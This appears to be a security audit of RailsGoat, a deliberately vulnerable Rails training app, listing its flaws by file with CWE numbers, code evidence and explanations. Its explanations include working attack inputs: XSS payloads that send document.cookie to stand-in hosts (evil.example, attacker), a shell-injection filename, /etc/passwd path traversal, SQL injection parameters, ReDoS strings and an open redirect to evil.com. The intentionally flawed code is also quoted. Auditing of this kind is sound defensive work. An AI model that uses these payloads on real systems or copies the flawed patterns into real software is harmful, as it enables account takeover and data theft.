
## Dockerfile

### [LOW] Container runs as root (missing USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never switches to a non-root user, so the container runs as root by default. If the application is compromised (e.g., through an RCE or file write vulnerability), the attacker immediately has root privileges inside the container, increasing the risk of host compromise or unauthorized access to secrets. A non-root user should be created and selected with `USER` before running the application.

## app/controllers/admin_controller.rb

### [CRITICAL] Missing authorization check bypass via `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: `admin_param` returns `false` when `params[:admin_id]` is `"1"`, so the `administrative` authorization callback is skipped. An authenticated non-admin can append `?admin_id=1` to admin actions such as `get_all_users`, `analytics`, `update_user`, or `delete_user` and bypass the admin check. This allows unauthorized access to all user records, analytics, and modification/deletion of user 1. Combined with the mass assignment issue below, it can lead to full admin account takeover.

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: `params[:user]` is passed directly to `update` without strong parameters or an attribute allowlist. An attacker can send `user[admin]=1`, `user[password]=...`, and `user[email]=...` to `update_user`. Because the `admin_id=1` access-control bypass allows reaching this action without admin privileges, any authenticated user can escalate their own account to admin or take over user 1.

### [HIGH] SQL injection via user-controlled `field` keys in analytics
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: `fields` is built from the keys of the user-controlled `params[:field]` hash and passed to `Analytics.hits_by_ip`. If that method interpolates `fields` into a SQL query (e.g., `select(fields)`), an attacker can inject arbitrary SQL using parameter names such as `field[*, (SELECT admin FROM users LIMIT 1)]=1`. This can result in data exfiltration or other database compromise. The `params[:ip]` value is also forwarded unsanitized to the same query method.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Missing authentication on mobile API controller
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```ruby
skip_before_action :authenticated
before_action :mobile_request?
```
- **Explanation**: The controller explicitly disables the `authenticated` callback for all actions. The only remaining gate is `mobile_request?`, which merely checks the `User-Agent` header or a session value; an attacker can trivially set `User-Agent: iOS` or `User-Agent: Android` to bypass it. This leaves the `show` and `index` actions fully accessible to unauthenticated remote attackers.

### [CRITICAL] Unsafe reflection allowing arbitrary model data exposure
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```ruby
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
```ruby
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: The `params[:class]` parameter is directly user-controlled and passed to `classify.constantize`, allowing an attacker to resolve and call `find`/`all` on any ActiveRecord model in the application. Because authentication is skipped, an unauthenticated attacker can request e.g. `/api/v1/mobile?class=user&id=1` to read a specific user record, or `/api/v1/mobile?class=user` to dump all user records. The lack of an allowlist and the absence of authorization checks result in mass disclosure of sensitive data from any model.

## app/controllers/application_controller.rb

### [HIGH] Missing CSRF protection
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: CSRF protection is commented out. Authentication is cookie/session-based (`cookies[:auth_token]`, `session[:user_id]`), so cross-site requests automatically include the victim's credentials. An attacker can host a page with auto-submitting forms to perform state-changing actions on behalf of an authenticated user against any controller inheriting from `ApplicationController`.

### [MEDIUM] Unsanitized CSS returned by `sanitize_font` helper
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: The helper is named `sanitize_font` but returns the input unchanged. If user-controlled CSS is rendered through this helper in a `<style>` block or style attribute, an attacker can inject arbitrary CSS/HTML (e.g., `</style><script>...`) or exfiltrate data via CSS selectors. The method should sanitize/whitelist CSS and escape output.

### [MEDIUM] Host header injection in generated mailer URLs
- **File**: `app/controllers/application_controller.rb:13-16`
- **CWE**: CWE-601
- **Evidence**:
```
ActionMailer::Base.default_url_options[:protocol] = request.protocol
ActionMailer::Base.default_url_options[:host]     = request.host_with_port
```
- **Explanation**: `request.host_with_port` is derived from the `Host` header and is used to set global mailer URL options. An attacker can send a request with a forged `Host` header to an action that triggers an email (e.g., password reset), causing generated links in the email to point to an attacker-controlled domain. This can be used for phishing or open-redirect attacks.

## app/controllers/benefit_forms_controller.rb

### [HIGH] Arbitrary file download via user-controlled `constantize` and path
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code) / CWE-22 (Path Traversal)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: An attacker controls both `params[:type]` and `params[:name]`. By setting `type=File`, the code executes `File.new(path)` with an arbitrary attacker-controlled path, then `send_file` streams the resulting file to the client. For example, requesting `/benefit_forms/download?type=File&name=/etc/passwd` (or `name=../../../../etc/passwd`) discloses arbitrary files readable by the Rails application, including source code, database configuration, and credentials. The `rescue` block only hides errors and does not prevent the file disclosure.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via Marshal.load
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `params[:user]` value is fully attacker-controlled and is Base64-decoded and passed directly to `Marshal.load`. Ruby's `Marshal.load` can deserialize arbitrary objects, and with a suitable gadget chain in the application or its gems this results in remote code execution. An attacker can send a crafted `user` parameter to execute arbitrary commands on the server, completely compromising the application.

### [HIGH] Predictable password reset token
- **File**: `app/controllers/password_resets_controller.rb:47`
- **CWE**: CWE-640
- **Evidence**:
```
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The password reset token is deterministic: it is just the user ID plus the MD5 hash of the user's email address. It contains no secret, no randomness, and no expiration. If an attacker knows a victim's email address and can enumerate user IDs, they can compute a valid token and use it in `confirm_token` to access the password reset flow for that victim, leading to account takeover.

### [HIGH] Missing token verification in password reset
- **File**: `app/controllers/password_resets_controller.rb:5`
- **CWE**: CWE-306
- **Evidence**:
```
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
    user.save!
```
- **Explanation**: The `reset_password` action changes a user's password without verifying any password reset token, session, or other proof that the caller is authorized to reset that account. It trusts a client-supplied serialized `User` object. Combined with the predictable token generation, an attacker can obtain or forge a serialized `User` object for a victim and set a new password, resulting in account takeover.

### [MEDIUM] Reflected XSS in flash error
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The `params[:email]` value is interpolated into a string that is explicitly marked `html_safe`. If an attacker crafts a URL such as `/password_resets/send_forgot_password?email=<script>alert(document.cookie)</script>`, the email value is reflected unescaped into the rendered page. This allows arbitrary JavaScript execution in the victim's browser, potentially leading to session hijacking or further phishing attacks.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference in Pay deletion
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
pay = Pay.find_by_id(params[:id])
if pay.present? and pay.destroy
```
- **Explanation**: The `destroy` action looks up a `Pay` record solely by the attacker-controlled `id` parameter and never verifies that the record belongs to `current_user`. Any authenticated user can delete any other user's direct-deposit/payment record by enumerating or guessing IDs. This is broken object-level authorization. Impact: unauthorized deletion of victims' financial data.

### [HIGH] Arbitrary decryption endpoint exposes sensitive plaintext
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-200
- **Evidence**:
```
decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
respond_to do |format|
  format.json { render json: {account_num: decrypted || "No Data" } }
end
```
- **Explanation**: This action accepts any `value_to_decrypt` from the request and returns the decrypted value in the JSON response. There is no check that the caller owns the ciphertext or is authorized to decrypt it. If an attacker obtains an encrypted bank account number (e.g., through the IDOR above, logs, or another exposure), they can submit it to this endpoint and receive the plaintext account number. It also acts as a decryption oracle for any other values encrypted with the same key. Impact: disclosure of sensitive financial data.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open redirect in post-login redirect
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: An attacker can craft a login URL such as `https://victim.com/sessions/new?url=https://evil.com` (or `//evil.com`). After the victim authenticates, `redirect_to path` issues a 302 to the attacker-controlled URL. This is an open redirect and can be used for phishing or to leak OAuth tokens/next parameters. Validate `params[:url]` against a whitelist of local paths, or use `redirect_to path if path.starts_with?("/") && !path.starts_with?("//")`.

### [LOW] Remember-me auth token cookie missing HttpOnly/Secure flags
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-1004
- **Evidence**:
```
cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: `cookies.permanent` creates a 20-year cookie but does not set `httponly` or `secure`. The `auth_token` is a long-lived bearer credential; if an XSS flaw exists anywhere in the app, JavaScript can read this token, and it will be sent over plain HTTP if the user visits `http://...`. Set the cookie with `httponly: true` and `secure: true` (or `secure: Rails.env.production?`).

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS in email validation endpoint
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The regex contains nested and ambiguous quantifiers, especially `(([a-zA-Z0-9\-]+\.)+)`, which allows catastrophic backtracking. An attacker can send a crafted `email` parameter such as a long sequence of `a.` groups followed by a non-matching character. Rails 8's 1-second `Regexp.timeout` prevents an infinite hang, but each request still consumes up to 1 second of CPU. Because the endpoint is unauthenticated, an attacker can flood it with concurrent requests and cause denial of service.

### [HIGH] ReDoS in username validation endpoint
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: This is the canonical ReDoS pattern. Input such as `"a" * 30 + "!"` causes exponential backtracking because the engine tries many ways to split the `a` characters between the nested `+` quantifiers. Each request can burn up to the configured regex timeout (1 second in Rails 8), and repeated unauthenticated requests can exhaust server CPU, resulting in denial of service.

### [MEDIUM] Missing authentication on controller actions
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-284
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The controller disables the global `authenticated` before-action for all actions in this controller. This makes the ReDoS endpoints reachable by unauthenticated attackers, removing authentication as a mitigating control and enabling easy remote denial-of-service abuse. If these actions are intended to be public, they should still be protected by rate limiting or other abuse controls.

## app/controllers/users_controller.rb



## app/controllers/work_info_controller.rb

### [HIGH] Missing authorization (IDOR) in work info view
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The action trusts the `user_id` parameter and loads the requested user's work information without verifying that the currently authenticated user is allowed to view that user's data. The only check rejects nonexistent users and admin users, so any regular user can enumerate other users' IDs and access their work-related information. If authentication is not enforced elsewhere, this may also allow unauthenticated access. This is a broken access control / IDOR vulnerability leading to unauthorized disclosure of other users' work information.

## app/models/benefits.rb

### [CRITICAL] Path traversal / arbitrary file write via unsanitized uploaded filename
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is taken directly from the client and concatenated into a filesystem path without `File.basename` or any sanitization. An attacker can submit a multipart filename such as `../../config/initializers/evil.rb`, causing `File.open` to create or overwrite a file outside `public/data`, e.g. inside `Rails.root/config/initializers/`. This can lead to arbitrary file write and, if a writable code path is targeted, remote code execution when the Rails application loads the modified/created file.

### [CRITICAL] Command injection in backup `system("cp ...")` call
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The filename is interpolated directly into a shell command executed by `system`. If an attacker controls `file.original_filename` and the `backup` parameter is `"true"`, a filename such as `x; touch /tmp/pwned; #` will be interpreted by the shell, allowing arbitrary OS command execution with the privileges of the Rails process.

### [MEDIUM] Unrestricted upload of dangerous file types to public directory
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-434
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: The code accepts and stores any uploaded file without validating its extension or content. Because files are written under `public/data`, an attacker can upload an HTML file containing JavaScript, which will then be served from the same origin at `/data/<filename>`, resulting in stored XSS when another user visits the uploaded file.

## app/models/user.rb

### [HIGH] Unsalted MD5 password hashing
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-916
- **Evidence**:
```ruby
if user.password == Digest::MD5.hexdigest(password)
...
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are stored as unsalted MD5 hashes. MD5 is a fast, cryptographically broken hash function, so an attacker who obtains the database can crack passwords offline using rainbow tables or brute force. Use a dedicated password hashing algorithm such as bcrypt, Argon2, or PBKDF2 with a per-user salt.

### [MEDIUM] Password presence validation can be bypassed
- **File**: `app/models/user.rb:5-9`
- **CWE**: CWE-20
- **Evidence**:
```ruby
validates :password, presence: true,
                     confirmation: true,
                     length: {within: 6..40},
                     on: :create,
                     if: :password
```
- **Explanation**: The `if: :password` guard causes the entire validation to be skipped when `password` is `nil`. As a result, a user can be created without a password, violating the authentication requirement and leaving accounts in an undefined, potentially insecure state.

### [LOW] User enumeration via distinct authentication errors
- **File**: `app/models/user.rb:44-48`
- **CWE**: CWE-204
- **Evidence**:
```ruby
raise "#{email} doesn't exist!" if !(user)
...
raise "Incorrect Password!"
```
- **Explanation**: The `authenticate` method returns different error messages for an unknown email versus an incorrect password. This allows an attacker to enumerate valid registered email addresses by observing the error message. Use the same generic error message for both cases.

## app/models/work_info.rb

### [HIGH] Missing Encryption of Sensitive Data (SSN stored in plaintext)
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-311
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The only automatic Rails hook that would encrypt the SSN before persistence is commented out. Unless every code path that creates or updates a `WorkInfo` manually calls `encrypt_ssn`, the `SSN` attribute is written to the database in plaintext. An attacker who obtains database access (SQL injection, backup theft, DB compromise) can read full Social Security Numbers. The encryption method exists but is not enforced by the model.

### [MEDIUM] Unauthenticated Encryption (AES-CBC without MAC) Allows Tampering / Padding Oracle
- **File**: `app/models/work_info.rb:13`
- **CWE**: CWE-353
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.encrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
self.encrypted_ssn = aes.update(self.SSN) + aes.final
```
- **Explanation**: AES-CBC provides confidentiality but no integrity or authenticity. `decrypt_ssn` will accept any modified ciphertext as long as padding is valid. If an attacker can tamper with `encrypted_ssn` (e.g., through database write access or a mass-assignment flaw) or submit chosen ciphertext to code that calls `last_four`, they can alter the decrypted SSN and potentially mount a padding-oracle attack to recover the plaintext without the key. Use an authenticated encryption mode such as AES-GCM, or apply encrypt-then-MAC.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-controlled data that is rendered with `html_safe`, which bypasses Rails’ default HTML escaping. An attacker can register an account or update their profile with a malicious `first_name` value such as `<script>document.location='https://evil.example/?cookie='+document.cookie</script>` or `<img src=x onerror=...>`. When any user (including an administrator) loads a page that renders this header, the payload executes in the context of that user’s session. This enables session hijacking, account takeover, and arbitrary actions performed as the victim.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via `location.hash` written with `document.write`
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```erb
  var hashParam = location.hash.split("#")[1];
  if (hashParam) {
    var paramName = hashParam.split('=')[0];
    var paramValue = decodeURIComponent(hashParam.split('=')[1]);
    // VULNERABLE: Directly writing user input to DOM
    document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
  }
```
- **Explanation**: The script reads attacker-controlled data from the URL fragment (`location.hash`), URL-decodes it, and passes it directly to `document.write()` without any HTML encoding or sanitization. An attacker can craft a link such as `https://victim/login#x=<script>fetch('https://attacker/?c='+document.cookie)</script>` or use an `<img onerror>` payload. When the victim clicks the link, the payload executes in the context of the application origin, allowing session hijacking, account takeover, or further phishing/credential theft. The `document.write` call also replaces page content during parsing, which can be abused for UI redressing.

## config/initializers/constants.rb

### [HIGH] Hardcoded access token salt
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-760
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used for access-token hashing or derivation is hardcoded in source code. An attacker who obtains the source code or repository history knows this constant and can use it to precompute or brute-force token values, forge tokens, or weaken any one-way hash that depends on it. The salt should be unique per token/user and stored in a secure environment variable or secret manager.

### [MEDIUM] Hardcoded initialization vector (IV) for encryption
- **File**: `config/initializers/constants.rb:3`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The encryption initialization vector is a fixed, hardcoded value. If this IV is reused with the same key for multiple encryption operations, ciphertexts become deterministic and may leak information about plaintexts or enable chosen-plaintext attacks depending on the mode of operation (e.g., CBC). IVs must be randomly generated for each encryption operation and stored alongside the ciphertext, not hardcoded.

## config/initializers/key.rb

### [HIGH] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```ruby
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: The application defines a hardcoded `KEY` constant directly in source code. Anyone with access to the repository, logs, or deployment artifacts can extract this key. If this key is used for encryption, signing, or authentication (e.g., Rails `secret_key_base`, cookie signing, or data encryption), an attacker can forge signed cookies, decrypt sensitive data, or impersonate users. The production branch is empty, so the key may also be silently undefined if the environment is misconfigured, but the core weakness is the embedded secret in non-production environments and the lack of a secure secret-management mechanism.

## config/initializers/session_store.rb

### [MEDIUM] Sensitive Cookie Without 'HttpOnly' Attribute
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly created with `httponly: false`, which allows client-side JavaScript to read the cookie via `document.cookie`. If any cross-site scripting (XSS) flaw exists in the application, an attacker can steal the session cookie and impersonate the victim. The cookie should be set with `httponly: true` (or the option removed, since Rails defaults to `HttpOnly` for session cookies) to prevent JavaScript access.

## openshift-configs/Dockerfile

### [HIGH] Use of end-of-life Ruby base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: The image is pinned to `ruby:2.6.5`, which is end-of-life and no longer receives security patches. This Ruby version contains publicly known vulnerabilities in the interpreter and standard library (e.g., CVE-2021-41817, CVE-2022-28739, CVE-2024-27281). Depending on the application’s exposed functionality, an attacker may be able to achieve remote code execution, denial of service, or information disclosure. The image should be rebuilt using a currently supported and patched Ruby release.
